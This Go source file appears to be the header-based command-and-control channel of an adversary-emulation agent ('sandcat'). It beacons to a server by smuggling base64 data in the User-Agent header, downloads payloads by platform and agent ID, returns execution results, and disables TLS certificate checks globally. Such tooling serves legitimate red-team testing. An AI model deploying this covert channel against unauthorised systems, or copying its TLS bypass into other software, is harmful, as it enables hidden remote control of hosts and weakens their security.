package contact

import (
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"

	"github.com/mitre/gocat/output"
)

var (
	API_BEACON_AGENT_HEADER = "/beacon/api/agent"
)

type AgentHeader struct {
	name             string
	client           *http.Client
	upstreamDestAddr string
	userAgent        string
}

func init() {
	CommunicationChannels["AgentHeader"] = &AgentHeader{name: "AgentHeader"}
}

// GetInstructions sends a beacon and returns response.
func (ag *AgentHeader) GetBeaconBytes(profile map[string]interface{}) []byte {
	data, err := json.Marshal(profile)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Cannot request beacon. Error with profile marshal: %s", err.Error()))
		return nil
	} else {
		address := fmt.Sprintf("%s%s", ag.upstreamDestAddr, API_BEACON_AGENT_HEADER)
		return ag.request(address, data)
	}
}

// Return the file bytes for the requested payload.
func (ag *AgentHeader) GetPayloadBytes(profile map[string]interface{}, payload string) ([]byte, string) {
	var payloadBytes []byte
	var filename string
	platform := profile["platform"]
	if platform != nil {
		address := fmt.Sprintf("%s/file/download", ag.upstreamDestAddr)
		req, err := http.NewRequest("POST", address, nil)
		if err != nil {
			output.VerbosePrint(fmt.Sprintf("[-] Failed to create HTTP request: %s", err.Error()))
			return nil, ""
		}
		req.Header.Set("file", payload)
		req.Header.Set("platform", platform.(string))
		req.Header.Set("paw", profile["paw"].(string))
		req.Header.Set("User-Agent", ag.userAgent)
		resp, err := ag.client.Do(req)
		if err != nil {
			output.VerbosePrint(fmt.Sprintf("[-] Error sending payload request: %s", err.Error()))
			return nil, ""
		}
		defer resp.Body.Close()
		if resp.StatusCode == ok {
			buf, err := io.ReadAll(resp.Body)
			if err != nil {
				output.VerbosePrint(fmt.Sprintf("[-] Error reading HTTP response: %s", err.Error()))
				return nil, ""
			}
			payloadBytes = buf
			if name_header, ok := resp.Header["Filename"]; ok {
				filename = filepath.Join(name_header[0])
			} else {
				output.VerbosePrint("[-] HTTP response missing Filename header.")
			}
		}
	}
	return payloadBytes, filename
}

// C2RequirementsMet determines if sandcat can use the selected comm channel
func (ag *AgentHeader) C2RequirementsMet(profile map[string]interface{}, c2Config map[string]string) (bool, map[string]string) {
	output.VerbosePrint(fmt.Sprintf("Beacon API=%s", API_BEACON_AGENT_HEADER))
	http.DefaultTransport.(*http.Transport).TLSClientConfig = &tls.Config{InsecureSkipVerify: true}

	// Set user agent string if provided
	if providedUserAgent, ok := c2Config["httpUserAgent"]; ok && len(providedUserAgent) > 0 {
		ag.userAgent = providedUserAgent
	}

	// Handle proxy gateway configuration.
	if proxyUrlStr, ok := c2Config["httpProxyGateway"]; ok && len(proxyUrlStr) > 0 {
		proxyUrl, err := url.Parse(proxyUrlStr)
		if err != nil {
			output.VerbosePrint(fmt.Sprintf("[!] Error - could not establish HTTP proxy requirements: %s", err.Error()))
			return false, nil
		}
		http.DefaultTransport.(*http.Transport).Proxy = http.ProxyURL(proxyUrl)
	}
	ag.client = &http.Client{Transport: http.DefaultTransport}

	return true, nil
}

func (ag *AgentHeader) SetUpstreamDestAddr(upstreamDestAddr string) {
	ag.upstreamDestAddr = upstreamDestAddr
}

// SendExecutionResults will send the execution results to the upstream destination.
func (ag *AgentHeader) SendExecutionResults(profile map[string]interface{}, result map[string]interface{}) {
	address := fmt.Sprintf("%s%s", ag.upstreamDestAddr, API_BEACON_AGENT_HEADER)
	profileCopy := make(map[string]interface{})
	for k, v := range profile {
		profileCopy[k] = v
	}
	results := make([]map[string]interface{}, 1)
	results[0] = result
	profileCopy["results"] = results
	data, err := json.Marshal(profileCopy)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Cannot send results. Error with profile marshal: %s", err.Error()))
	} else {
		ag.request(address, data)
	}
}

func (ag *AgentHeader) GetName() string {
	return ag.name
}

func (ag *AgentHeader) SupportsContinuous() bool {
	return false
}

func (ag *AgentHeader) UploadFileBytes(
	profile map[string]interface{},
	uploadName string,
	data []byte,
) error {
	return errors.New("file upload is disabled")
}

func (ag *AgentHeader) request(address string, data []byte) []byte {

	req, err := http.NewRequest("POST", address, nil)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Failed to create HTTP request: %s", err.Error()))
		return nil
	}

	reqdata := base64.StdEncoding.EncodeToString(data)
	req.Header.Set("User-Agent", reqdata)
	resp, err := ag.client.Do(req)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Failed to perform HTTP request: %s", err.Error()))
		return nil
	}
	defer resp.Body.Close()
	respData := resp.Header.Get("User-Agent")

	decodedBody, err := base64.StdEncoding.DecodeString(respData)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Failed to decode JWT data respons: %s", err.Error()))
		return nil
	}
	return decodedBody

}
